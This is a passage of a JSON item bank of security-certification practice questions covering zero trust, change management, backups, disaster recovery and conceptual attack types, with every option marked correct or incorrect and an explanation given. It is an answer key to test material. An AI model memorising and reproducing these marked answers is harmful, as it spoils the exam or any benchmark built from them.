encrypt","correct":false},{"id":"D","text":"Hash then encrypt","correct":false}],"explanation":"Hashing then digitally signing provides integrity and nonrepudiation.","reference":"Objective 1.4"},{"id":"r143","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A research lab needs a physical access control that can make judgment calls, such as admitting a known visitor whose badge failed while turning away an unknown person. Which control is MOST flexible?","options":[{"id":"A","text":"Video surveillance","correct":false},{"id":"B","text":"Security guards","correct":true},{"id":"C","text":"Access badges","correct":false},{"id":"D","text":"Access control vestibules","correct":false}],"explanation":"Security guards provide the most flexibility as they can make judgment calls.","reference":"Objective 3.1"},{"id":"r144","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"In a NIST zero-trust architecture, which component evaluates contextual signals against policy to grant or deny each request?","options":[{"id":"A","text":"Policy Engine","correct":true},{"id":"B","text":"Policy Administrator","correct":false},{"id":"C","text":"Policy Enforcement Point","correct":false},{"id":"D","text":"Trust Algorithm","correct":false}],"explanation":"The Policy Engine renders the access decision; the Administrator and PEP execute it.","reference":"Objective 4.6"},{"id":"r145","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"Two parties that have never met need to agree on a symmetric session key over an untrusted network. Which problem does asymmetric cryptography solve in this scenario?","options":[{"id":"A","text":"Evil twin prevention","correct":false},{"id":"B","text":"Collision resistance","correct":false},{"id":"C","text":"Key length management","correct":false},{"id":"D","text":"Key exchange","correct":true}],"explanation":"Asymmetric encryption solves the key exchange problem using public/private key pairs.","reference":"Objective 1.4"},{"id":"r146","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A cloud provider offers a dedicated HSM service for an application's key material. Which capability is the HSM LEAST likely to provide?","options":[{"id":"A","text":"Validating secure boot","correct":true},{"id":"B","text":"Key generation","correct":false},{"id":"C","text":"Encrypting/decrypting data","correct":false},{"id":"D","text":"Creating digital signatures","correct":false}],"explanation":"HSMs are for key management and crypto operations, not boot validation (that's TPM).","reference":"Objective 3.2"},{"id":"r147","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"During change planning, a team lists \"database link, SSO connector, and NTP\" alongside the change. Which change-management element are these?","options":[{"id":"A","text":"Allowed services","correct":false},{"id":"B","text":"Standard operating procedures","correct":false},{"id":"C","text":"Denied services","correct":false},{"id":"D","text":"Dependencies","correct":true}],"explanation":"Other systems the change relies on are dependencies that must be evaluated for impact.","reference":"Objective 1.3"},{"id":"r148","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A change manager is reviewing which change management activities need input from business owners, finance or legal. Which activity is typically handled by the technical team alone, without stakeholders outside IT?","options":[{"id":"A","text":"Impact analysis","correct":false},{"id":"B","text":"Change approval process","correct":false},{"id":"C","text":"Determining maintenance window","correct":false},{"id":"D","text":"Building backout plan","correct":true}],"explanation":"Building the backout plan is typically an internal IT technical activity.","reference":"Objective 5.1"},{"id":"r149","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"A security team deploys a server with intentionally weak services and fake data on an isolated segment to attract attackers and record their techniques. What is this server called?","options":[{"id":"A","text":"Tarpit","correct":false},{"id":"B","text":"Beehive","correct":false},{"id":"C","text":"Honeypot","correct":true},{"id":"D","text":"IDS","correct":false}],"explanation":"A honeypot is specifically designed to attract and capture attacker activity.","reference":"Objective 2.5"},{"id":"r150","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"An organization reserves Saturdays from 02:00 to 04:00 for approved changes because user impact is lowest then. What is this period called?","options":[{"id":"A","text":"Allocated downtime","correct":false},{"id":"B","text":"Unscheduled outage","correct":false},{"id":"C","text":"Allowed outage","correct":false},{"id":"D","text":"Maintenance window","correct":true}],"explanation":"A maintenance window is a scheduled period reserved for system changes.","reference":"Objective 4.1"},{"id":"r151","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"Before approving a firewall migration, the change manager asks which systems, integrations and services depend on the current firewall so the impact can be judged. What information helps MOST with this assessment?","options":[{"id":"A","text":"List of dependencies","correct":true},{"id":"B","text":"Backout plan","correct":false},{"id":"C","text":"Estimated downtime","correct":false},{"id":"D","text":"Stakeholder list","correct":false}],"explanation":"Understanding dependencies helps assess the full impact of changes.","reference":"Objective 5.2"},{"id":"r152","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"An engineer must estimate how long a production upgrade will take to complete so the change can be scheduled. Which method gives the MOST reliable estimate?","options":[{"id":"A","text":"Average from recent changes","correct":false},{"id":"B","text":"Contact vendor","correct":false},{"id":"C","text":"Use fixed maintenance window","correct":false},{"id":"D","text":"Perform change in test environment","correct":true}],"explanation":"Testing in a test environment provides the most accurate downtime estimate.","reference":"Objective 4.1"},{"id":"r153","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A change policy restricts risky activity during a production freeze window. Which activity should normally still be allowed to run automatically during the window?","options":[{"id":"A","text":"Patching","correct":false},{"id":"B","text":"Changing hostnames","correct":false},{"id":"C","text":"Scaling clustered systems","correct":true},{"id":"D","text":"Modifying DB configs","correct":false}],"explanation":"Scaling clustered systems up/down should remain available for operational flexibility during changes.","reference":"Objective 1.3"},{"id":"r154","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"Users report that their documents now end in .locked, cannot be opened, and a text file demands payment in cryptocurrency for a decryption key. Which malware is this?","options":[{"id":"A","text":"Worm","correct":false},{"id":"B","text":"Adware","correct":false},{"id":"C","text":"Ransomware","correct":true},{"id":"D","text":"Spyware","correct":false}],"explanation":"Ransomware encrypts victim files and demands cryptocurrency payment for decryption.","reference":"Objective 2.4"},{"id":"r155","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A conference attendee connects to an access point broadcasting the hotel's exact SSID, but it is a laptop in the lobby that captures credentials. Which attack is this?","options":[{"id":"A","text":"Deauthentication","correct":false},{"id":"B","text":"War driving","correct":false},{"id":"C","text":"Bluesnarfing","correct":false},{"id":"D","text":"Evil twin","correct":true}],"explanation":"Evil twin attacks create a fake AP with the same SSID to intercept traffic.","reference":"Objective 2.4"},{"id":"r156","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"A security team needs a single platform that ingests logs from firewalls, endpoints, and cloud and alerts on cross-source correlations. Which tool BEST fits?","options":[{"id":"A","text":"Endpoint antivirus with central reporting","correct":false},{"id":"B","text":"A patch manager that reports missing updates","correct":false},{"id":"C","text":"A VLAN-aware switch with port mirroring","correct":false},{"id":"D","text":"SIEM with correlation rules","correct":true}],"explanation":"A SIEM is purpose-built to centralize multi-source telemetry and correlate it into actionable alerts.","reference":"Objective 4.4"},{"id":"r157","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An online store keeps seeing SQL injection and cross-site scripting attempts against its checkout page, so the team deploys a web application firewall. What does a WAF protect against?","options":[{"id":"A","text":"Web application attacks (SQLi, XSS)","correct":true},{"id":"B","text":"Physical intrusion into the hosting facility","correct":false},{"id":"C","text":"Volumetric network-layer DDoS floods","correct":false},{"id":"D","text":"Spam and phishing email sent to customers","correct":false}],"explanation":"A Web Application Firewall filters and monitors HTTP traffic against web attacks.","reference":"Objective 3.2"},{"id":"r158","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A backup plan runs a full backup on Sunday. On Wednesday, the job copies every file changed since Sunday, even if it was already copied on Monday or Tuesday. Which backup type is this?","options":[{"id":"A","text":"Differential","correct":true},{"id":"B","text":"Full","correct":false},{"id":"C","text":"Incremental","correct":false},{"id":"D","text":"Snapshot","correct":false}],"explanation":"Differential backup copies all changes since the last full backup.","reference":"Objective 4.1"},{"id":"r159","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A board asks the CISO to report maturity across five functions: Identify, Protect, Detect, Respond and Recover. Which framework uses this structure?","options":[{"id":"A","text":"NIST CSF","correct":true},{"id":"B","text":"ISO 27001","correct":false},{"id":"C","text":"CIS Controls","correct":false},{"id":"D","text":"ISO 31000","correct":false}],"explanation":"NIST Cybersecurity Framework organizes around these five core functions.","reference":"Objective 5.1"},{"id":"r160","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An architect wants to drop malicious traffic in real time at the network edge rather than just be alerted to it. Which deployment BEST satisfies this requirement?","options":[{"id":"A","text":"An IDS connected to a SPAN port","correct":false},{"id":"B","text":"Host-based antivirus on every server","correct":false},{"id":"C","text":"A jump server for all administrative access","correct":false},{"id":"D","text":"IPS placed inline with traffic","correct":true}],"explanation":"Only an inline IPS can block packets as they pass; an IDS on a SPAN port can only observe.","reference":"Objective 3.2"},{"id":"r161","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"Before a penetration test, the tester wants to enumerate which TCP and UDP ports are listening on each host and which services are running. Which type of scan is this?","options":[{"id":"A","text":"Vulnerability scan","correct":false},{"id":"B","text":"Port scan","correct":true},{"id":"C","text":"Compliance scan","correct":false},{"id":"D","text":"Credential scan","correct":false}],"explanation":"Port scanning identifies open ports and running services on target systems.","reference":"Objective 4.3"},{"id":"r162","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"Researchers see a niche industry forum quietly serving exploit code only to visitors from a few defense contractors. Which attack pattern BEST describes this?","options":[{"id":"A","text":"Volumetric DDoS","correct":false},{"id":"B","text":"Watering hole attack","correct":true},{"id":"C","text":"Tailgating","correct":false},{"id":"D","text":"USB drop","correct":false}],"explanation":"Compromising a site that the target population frequents and serving payloads selectively is a watering hole.","reference":"Objective 2.2"},{"id":"r163","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"A company signs a contract with its cloud provider guaranteeing 99.95% monthly uptime, with service credits if the target is missed. Which document contains these terms?","options":[{"id":"A","text":"SLA","correct":true},{"id":"B","text":"MOA","correct":false},{"id":"C","text":"NDA","correct":false},{"id":"D","text":"BPA","correct":false}],"explanation":"An SLA (Service Level Agreement) defines expected service levels and metrics.","reference":"Objective 5.3"},{"id":"r164","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"A vendor receives an exploit for a flaw they had no prior knowledge of and for which no patch exists. Which term BEST classifies this flaw?","options":[{"id":"A","text":"Legacy vulnerability","correct":false},{"id":"B","text":"Misconfiguration","correct":false},{"id":"C","text":"End-of-life defect","correct":false},{"id":"D","text":"Zero-day vulnerability","correct":true}],"explanation":"A zero-day is a flaw unknown to the vendor with no available fix at the time of exploitation.","reference":"Objective 2.3"},{"id":"r165","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A company places a reverse proxy in front of its web servers. External clients connect only to the proxy, which terminates TLS and forwards requests internally. Which security benefit does the reverse proxy provide?","options":[{"id":"A","text":"Caches client requests to reduce bandwidth only","correct":false},{"id":"B","text":"Encrypts DNS traffic between the clients and servers","correct":false},{"id":"C","text":"Blocks every inbound connection from the Internet","correct":false},{"id":"D","text":"Hides internal servers from external clients","correct":true}],"explanation":"A reverse proxy sits in front of servers, hiding internal infrastructure from clients.","reference":"Objective 3.2"},{"id":"r166","type":"mcq-single","domain":"4.0","obj":"4.8","stem":"A SOC wants every analyst to follow the same step-by-step actions when a phishing alert fires. Which artifact BEST captures this?","options":[{"id":"A","text":"A risk register entry describing phishing","correct":false},{"id":"B","text":"A network diagram of the email infrastructure","correct":false},{"id":"C","text":"A documented playbook for the phishing scenario","correct":true},{"id":"D","text":"A vendor SLA for the secure email gateway","correct":false}],"explanation":"Playbooks codify the consistent procedure analysts follow for a specific incident type.","reference":"Objective 4.8"},{"id":"r167","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"Before signing with a new payroll SaaS provider, the security team reviews the vendor's SOC 2 report, questionnaire answers and breach history. Which activity is this?","options":[{"id":"A","text":"Vendor risk assessment","correct":true},{"id":"B","text":"Penetration test","correct":false},{"id":"C","text":"Gap analysis","correct":false},{"id":"D","text":"Tabletop exercise","correct":false}],"explanation":"Vendor risk assessments evaluate third-party security practices before engagement.","reference":"Objective 5.3"},{"id":"r168","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A user is logged into their bank in one tab and visits a malicious site in another that auto-submits a hidden funds-transfer form to the bank. Which attack is being attempted?","options":[{"id":"A","text":"Cross-site request forgery","correct":true},{"id":"B","text":"SQL injection","correct":false},{"id":"C","text":"Session hijacking","correct":false},{"id":"D","text":"SYN flood","correct":false}],"explanation":"CSRF abuses the victim's authenticated session to submit attacker-chosen requests.","reference":"Objective 2.4"},{"id":"r169","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A web tier is overwhelmed by traffic and one server keeps melting down while others sit idle. Which control BEST resolves this?","options":[{"id":"A","text":"Enable full-disk encryption on the busy server","correct":false},{"id":"B","text":"Move the database to a faster disk","correct":false},{"id":"C","text":"Block ICMP at the firewall","correct":false},{"id":"D","text":"Add a load balancer to distribute requests across the pool","correct":true}],"explanation":"Load balancers spread requests so no single backend becomes the hotspot.","reference":"Objective 3.4"},{"id":"r170","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"An analyst wants endpoint telemetry to detect a suspicious script, isolate the host, and preserve forensic data. Which tool category fits BEST?","options":[{"id":"A","text":"Endpoint detection and response (EDR)","correct":true},{"id":"B","text":"External data repository","correct":false},{"id":"C","text":"Enterprise digital rights management","correct":false},{"id":"D","text":"Encrypted data recovery appliance","correct":false}],"explanation":"EDR continuously monitors endpoint behavior, can contain the host, and retains telemetry for investigation.","reference":"Objective 4.4"},{"id":"r171","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"Before designing a continuity plan, an analyst must identify which business processes are critical and what an outage costs per hour. Which assessment delivers this?","options":[{"id":"A","text":"Penetration test","correct":false},{"id":"B","text":"Vendor risk questionnaire","correct":false},{"id":"C","text":"Business Impact Analysis (BIA)","correct":true},{"id":"D","text":"Tabletop exercise","correct":false}],"explanation":"A BIA quantifies criticality and impact, feeding RTO/RPO targets in the BCP.","reference":"Objective 5.2"},{"id":"r172","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A forum lets users post comments that are displayed to other visitors without encoding. An attacker posts a script that steals session cookies from anyone who views the page. Which attack is this?","options":[{"id":"A","text":"SQL injection","correct":false},{"id":"B","text":"XSS (Cross-Site Scripting)","correct":true},{"id":"C","text":"Brute force","correct":false},{"id":"D","text":"ARP poisoning","correct":false}],"explanation":"XSS exploits the trust a user has for a website by injecting malicious scripts.","reference":"Objective 2.4"},{"id":"r173","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A firm requires the lowest possible RTO for its trading platform after a regional outage. Which DR site type BEST meets this?","options":[{"id":"A","text":"Hot site with continuous replication","correct":true},{"id":"B","text":"Cold site with shipped tapes","correct":false},{"id":"C","text":"Warm site with weekly syncs","correct":false},{"id":"D","text":"Mobile site with prebuilt trailer","correct":false}],"explanation":"A hot site is fully operational and continuously synchronized for near-instant failover.","reference":"Objective 3.4"},{"id":"r174","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"Customer records with Social Security numbers are being emailed to personal accounts. Which control is designed to block this?","options":[{"id":"A","text":"Data loss prevention (DLP)","correct":true},{"id":"B","text":"Digital license protection","correct":false},{"id":"C","text":"Dynamic link protocol filtering","correct":false},{"id":"D","text":"Distributed layer processing","correct":false}],"explanation":"DLP inspects content and blocks unauthorized transfers of sensitive data such as PII.","reference":"Objective 4.4"},{"id":"r175","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"Leadership wants risk reported in dollars to support insurance decisions. Which analysis approach should the risk team use?","options":[{"id":"A","text":"Qualitative analysis with high/medium/low ratings","correct":false},{"id":"B","text":"Heat-map ranking only","correct":false},{"id":"C","text":"Maturity-model scoring","correct":false},{"id":"D","text":"Quantitative analysis using SLE, ARO, and ALE","correct":true}],"explanation":"Quantitative analysis produces monetary loss estimates needed for insurance and ROI decisions.","reference":"Objective 5.2"},{"id":"r176","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"Users report being redirected to \"bnak0famerica.com\" after mistyping their bank URL. Which attack are they experiencing?","options":[{"id":"A","text":"Pharming via DNS cache poisoning","correct":false},{"id":"B","text":"Session hijacking","correct":false},{"id":"C","text":"Typosquatting on look-alike domains","correct":true},{"id":"D","text":"MAC spoofing","correct":false}],"explanation":"Typosquatters register misspelled domains to capture mistyped traffic.","reference":"Objective 2.2"},{"id":"r177","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"An organization can tolerate a 48-hour RTO and wants to minimize standby costs. Which alternate site BEST balances cost and recovery time?","options":[{"id":"A","text":"Cold site with power and space only","correct":false},{"id":"B","text":"Warm site with partial equipment","correct":true},{"id":"C","text":"Hot site with continuous replication","correct":false},{"id":"D","text":"Cloud failover with no standby site","correct":false}],"explanation":"A warm site provides preinstalled equipment that can be brought up within the 48-hour window without paying for full hot-site readiness.","reference":"Objective 3.4"},{"id":"r178","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"Visitor laptops keep connecting to the corporate LAN with outdated antivirus. Which control BEST enforces a posture check before granting access?","options":[{"id":"A","text":"A MAC address allow-list on every access switch","correct":false},{"id":"B","text":"A VPN with split tunnelling for visitor laptops","correct":false},{"id":"C","text":"SNMPv3 monitoring enabled on the access switches","correct":false},{"id":"D","text":"Network Access Control (NAC) with health assessment","correct":true}],"explanation":"NAC interrogates endpoints and admits only those meeting policy, blocking out-of-compliance devices.","reference":"Objective 4.5"},{"id":"r179","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"Before sharing source code with a contractor, legal asks for an agreement that obligates the contractor to keep the code confidential. Which document is appropriate?","options":[{"id":"A","text":"Non-Disclosure Agreement (NDA)","correct":true},{"id":"B","text":"Service Level Agreement (SLA)","correct":false},{"id":"C","text":"Memorandum of Understanding (MOU)","correct":false},{"id":"D","text":"Master Service Agreement (MSA)","correct":false}],"explanation":"An NDA legally binds the receiving party to protect disclosed confidential information.","reference":"Objective 5.3"},{"id":"r180","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"An attacker exploits a kernel flaw to move from a standard user shell to root on a Linux host. Which technique are they performing?","options":[{"id":"A","text":"Lateral movement","correct":false},{"id":"B","text":"Reconnaissance","correct":false},{"id":"C","text":"Data exfiltration","correct":false},{"id":"D","text":"Privilege escalation","correct":true}],"explanation":"Gaining higher-than-authorized rights on the same host is privilege escalation.","reference":"Objective 2.4"},{"id":"r181","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A company must publish a customer portal but keep its ERP isolated from the internet. Which design BEST meets this?","options":[{"id":"A","text":"Place both systems in the internal LAN behind the firewall","correct":false},{"id":"B","text":"Expose the ERP through port forwarding with a strong password","correct":false},{"id":"C","text":"Place the portal in a screened subnet (DMZ) and keep ERP internal","correct":true},{"id":"D","text":"Host both systems directly on the firewall appliance","correct":false}],"explanation":"A DMZ isolates internet-facing services from the internal network, exactly the requirement.","reference":"Objective 3.2"},{"id":"r182","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"A SOC wants to study attacker tooling without risking production. Which deployment BEST meets this need?","options":[{"id":"A","text":"A mirror of the production database for analysis","correct":false},{"id":"B","text":"A hot standby web server in the same network","correct":false},{"id":"C","text":"A monitored honeypot in an isolated segment","correct":true},{"id":"D","text":"An additional load balancer to absorb attack traffic","correct":false}],"explanation":"A honeypot in an isolated segment captures attacker behavior with no production exposure.","reference":"Objective 4.4"},{"id":"r183","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"A risk register lists SLE = $20,000 and ARO = 0.5 for a specific threat. What is the ALE the analyst should record?","options":[{"id":"A","text":"$20,000","correct":false},{"id":"B","text":"$10,000","correct":true},{"id":"C","text":"$40,000","correct":false},{"id":"D","text":"$100,000","correct":false}],"explanation":"ALE = SLE × ARO, so 20,000 × 0.5 = $10,000.","reference":"Objective 5.2"},{"id":"r184","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"After a breach, IR finds a kernel module that hides specific PIDs and network sockets from standard tools. Which malware family BEST matches this behavior?","options":[{"id":"A","text":"Rootkit","correct":true},{"id":"B","text":"Adware","correct":false},{"id":"C","text":"Spyware","correct":false},{"id":"D","text":"Worm","correct":false}],"explanation":"Kernel-level concealment of processes and connections is the signature behavior of a rootkit.","reference":"Objective 2.4"},{"id":"r185","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A platform team wants infrastructure changes to be peer-reviewed in pull requests and reproducible across environments. Which approach BEST supports this?","options":[{"id":"A","text":"Manual configuration through the cloud console with screenshots","correct":false},{"id":"B","text":"Infrastructure as Code (IaC) with templates in version control","correct":true},{"id":"C","text":"Ad-hoc shell scripts that each admin keeps locally","correct":false},{"id":"D","text":"Step-by-step build instructions maintained in a wiki","correct":false}],"explanation":"IaC files in version control enable review, reproducibility, and rollback.","reference":"Objective 3.1"},{"id":"r186","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"A network engineer must deploy a sensor that can BLOCK malicious packets, not merely log them. Where should the sensor be placed?","options":[{"id":"A","text":"Off a SPAN port for passive capture","correct":false},{"id":"B","text":"On the management VLAN only","correct":false},{"id":"C","text":"Inline in the traffic path","correct":true},{"id":"D","text":"On a remote analyst workstation","correct":false}],"explanation":"Only an inline placement allows the sensor (IPS) to drop offending packets in real time.","reference":"Objective 4.5"},{"id":"r187","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"After repeated phishing-driven incidents, leadership funds an awareness program. Which outcome BEST justifies the spend?","options":[{"id":"A","text":"Eliminating the need for the secure email gateway","correct":false},{"id":"B","text":"Replacing MFA enrollment for staff who complete training","correct":false},{"id":"C","text":"Measurable reduction in user click rates on simulated phishing","correct":true},{"id":"D","text":"Removing endpoint antivirus from trained users' laptops","correct":false}],"explanation":"Tracking simulated-phish click-rate reductions ties training to a quantifiable risk metric.","reference":"Objective 5.6"},{"id":"r188","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"An organization wants employees to escalate suspicious emails to security quickly. Which awareness practice BEST supports this?","options":[{"id":"A","text":"A one-click email reporting button","correct":true},{"id":"B","text":"Longer password expiration policies","correct":false},{"id":"C","text":"Disabling the help desk portal","correct":false},{"id":"D","text":"Annual generic security memo","correct":false}],"explanation":"Frictionless reporting (one-click button) drives rapid user escalation and gives analysts early phishing signals.","reference":"Objective 5.6"},{"id":"r189","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"A web app checks if a file exists, then opens it as root moments later. An attacker swaps the file in the gap and reads /etc/shadow. Which class of vulnerability is this?","options":[{"id":"A","text":"Race condition (TOCTOU)","correct":true},{"id":"B","text":"SQL injection","correct":false},{"id":"C","text":"Buffer overflow","correct":false},{"id":"D","text":"Cross-site scripting","correct":false}],"explanation":"A time-of-check to time-of-use race lets the attacker change state between the check and the action.","reference":"Objective 2.3"},{"id":"r190","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A QA team needs realistic-looking customer records to test reporting but must not expose real PII. Which control BEST satisfies this?","options":[{"id":"A","text":"Full-disk encryption on every QA server","correct":false},{"id":"B","text":"TLS between the QA application and its database","correct":false},{"id":"C","text":"Data masking that replaces PII with realistic synthetic values","correct":true},{"id":"D","text":"Hashing every customer field with SHA-256","correct":false}],"explanation":"Masking provides realistic but non-sensitive data so testing is meaningful without PII exposure.","reference":"Objective 3.3"},{"id":"r191","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"Before a risky hypervisor upgrade, an admin captures the current state of a virtual machine so it can be reverted in seconds. Which backup method is this?","options":[{"id":"A","text":"Incremental","correct":false},{"id":"B","text":"Differential","correct":false},{"id":"C","text":"Snapshot","correct":true},{"id":"D","text":"Archive","correct":false}],"explanation":"Snapshots capture the complete state of a system at a point in time.","reference":"Objective 4.1"},{"id":"r192","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"To reduce internal fraud, a CFO asks that no single employee can both initiate and approve a wire transfer. Which control BEST enforces this?","options":[{"id":"A","text":"Mandatory vacation","correct":false},{"id":"B","text":"Job rotation","correct":false},{"id":"C","text":"Least privilege","correct":false},{"id":"D","text":"Separation of duties","correct":true}],"explanation":"Separation of duties splits a sensitive transaction so collusion is required to abuse it.","reference":"Objective 5.1"},{"id":"r193","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A disgruntled developer plants code that wipes a database if their HR record is ever marked terminated. Which malware type BEST describes this?","options":[{"id":"A","text":"Worm","correct":false},{"id":"B","text":"Adware","correct":false},{"id":"C","text":"Logic bomb","correct":true},{"id":"D","text":"Rootkit","correct":false}],"explanation":"Code that detonates only when specific conditions are met is a logic bomb.","reference":"Objective 2.4"},{"id":"r194","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A file server's storage array is configured as RAID 5 across five disks so it keeps running if one disk fails. What does RAID 5 provide?","options":[{"id":"A","text":"Striping with distributed parity for fault tolerance","correct":true},{"id":"B","text":"Mirroring of every block to a second disk only","correct":false},{"id":"C","text":"Striping across disks with no redundancy","correct":false},{"id":"D","text":"A full nightly backup of the array","correct":false}],"explanation":"RAID 5 stripes data with distributed parity, tolerating a single drive failure.","reference":"Objective 3.4"},{"id":"r195","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"An auditor asks the difference between the recent vulnerability scan and the upcoming penetration test. Which statement is correct?","options":[{"id":"A","text":"Both produce the same evidence and can be used interchangeably","correct":false},{"id":"B","text":"The scan identifies potential weaknesses; the pen test attempts to exploit them","correct":true},{"id":"C","text":"The scan exploits flaws; the pen test only enumerates them","correct":false},{"id":"D","text":"Neither requires written authorization from the system owner","correct":false}],"explanation":"Scanning enumerates exposure; pen testing validates impact through controlled exploitation.","reference":"Objective 4.3"},{"id":"r196","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"An online merchant stores and processes credit card numbers. Which standard governs the security of this data?","options":[{"id":"A","text":"HIPAA","correct":false},{"id":"B","text":"GDPR","correct":false},{"id":"C","text":"PCI-DSS","correct":true},{"id":"D","text":"SOX","correct":false}],"explanation":"PCI-DSS sets security standards for organizations handling payment card data.","reference":"Objective 5.4"},{"id":"r197","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"Customers report that even when typing the bank URL correctly they land on a fake site. Investigation finds altered DNS responses on the recursive resolver. Which attack is in progress?","options":[{"id":"A","text":"Pharming via DNS poisoning","correct":true},{"id":"B","text":"Typosquatting","correct":false},{"id":"C","text":"Session fixation","correct":false},{"id":"D","text":"ARP spoofing on the customer LAN","correct":false}],"explanation":"Redirecting correctly-typed lookups via DNS manipulation is pharming.","reference":"Objective 2.4"},{"id":"r198","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A company terminates thousands of remote-worker IPsec tunnels at one HQ device. Which appliance BEST fits this role?","options":[{"id":"A","text":"Layer-2 access switch","correct":false},{"id":"B","text":"Wireless access point","correct":false},{"id":"C","text":"SAN controller","correct":false},{"id":"D","text":"VPN concentrator","correct":true}],"explanation":"VPN concentrators are purpose-built to scale tunnel termination, encryption, and authentication.","reference":"Objective 3.2"},{"id":"r199","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"An MDM admin must wipe corporate data automatically when a phone leaves the campus. Which control BEST enables this?","options":[{"id":"A","text":"Containerization of corporate apps without any location policy","correct":false},{"id":"B","text":"Disabling Bluetooth whenever the phone is off campus","correct":false},{"id":"C","text":"A geofence that triggers an MDM action when the device exits the boundary","correct":true},{"id":"D","text":"A shorter screen lock timeout when the phone is idle","correct":false}],"explanation":"Geofencing fires policy actions (like wipe) when devices cross a defined geographic boundary.","reference":"Objective 4.1"},{"id":"r200","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"During an audit, the assessor distinguishes between policy and procedure documents. Which statement BEST captures the difference?","options":[{"id":"A","text":"They are interchangeable and can be used for the same purpose","correct":false},{"id":"B","text":"Policy is technical; procedure is managerial and set by leadership","correct":false},{"id":"C","text":"Policy states what must be done; procedure states how to do it","correct":true},{"id":"D","text":"Policy is optional guidance; procedure is the mandatory rule","correct":false}],"explanation":"Policies set required outcomes; procedures define the executable steps to meet them.","reference":"Objective 5.1"},{"id":"r201","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A user installs a free PDF reader from an unofficial site and later notices it secretly opens a remote shell on their PC. Which malware BEST describes this software?","options":[{"id":"A","text":"Worm","correct":false},{"id":"B","text":"Ransomware","correct":false},{"id":"C","text":"Trojan horse","correct":true},{"id":"D","text":"Rootkit","correct":false}],"explanation":"Malware delivered as apparently legitimate software with hidden malicious payload is a Trojan.","reference":"Objective 2.4"},{"id":"r202","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A school must enforce content filtering and cache popular sites for outbound web traffic. Which appliance BEST meets both needs?","options":[{"id":"A","text":"A reverse proxy in the data center in front of the web servers","correct":false},{"id":"B","text":"Forward proxy server with URL filtering and caching","correct":true},{"id":"C","text":"An email gateway with URL rewriting","correct":false},{"id":"D","text":"A load balancer distributing outbound connections","correct":false}],"explanation":"A forward proxy intermediates client web traffic, enabling URL filtering and content caching.","reference":"Objective 3.2"},{"id":"r203","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"A government agency uses a suite of standards to express vulnerabilities and configuration checks in machine-readable form so different scanners report consistently. What does SCAP stand for?","options":[{"id":"A","text":"Secure Communications Access Point","correct":false},{"id":"B","text":"Standard Compliance Assessment Program","correct":false},{"id":"C","text":"System Configuration Analysis Platform","correct":false},{"id":"D","text":"Security Content Automation Protocol","correct":true}],"explanation":"SCAP is a suite of specifications for automating vulnerability management and compliance.","reference":"Objective 4.3"},{"id":"r204","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"During an M&A review, counsel says the firm performed due diligence and is now performing due care. Which statement BEST distinguishes the two?","options":[{"id":"A","text":"They are interchangeable terms for the same legal duty","correct":false},{"id":"B","text":"Due diligence is the investigation; due care is acting reasonably on what was learned","correct":true},{"id":"C","text":"Due care is the investigation; due diligence is acting on it","correct":false},{"id":"D","text":"Both apply only after an incident has been confirmed","correct":false}],"explanation":"Due diligence gathers facts; due care is the ongoing reasonable action that follows.","reference":"Objective 5.1"},{"id":"r205","type":"mcq-multi","domain":"1.0","obj":"1.4","stem":"**SELECT TWO.** A developer must store fingerprints of software builds so any later change to the files can be detected. Which TWO of the following are hashing algorithms suited to producing such fingerprints, even if one is considered weak 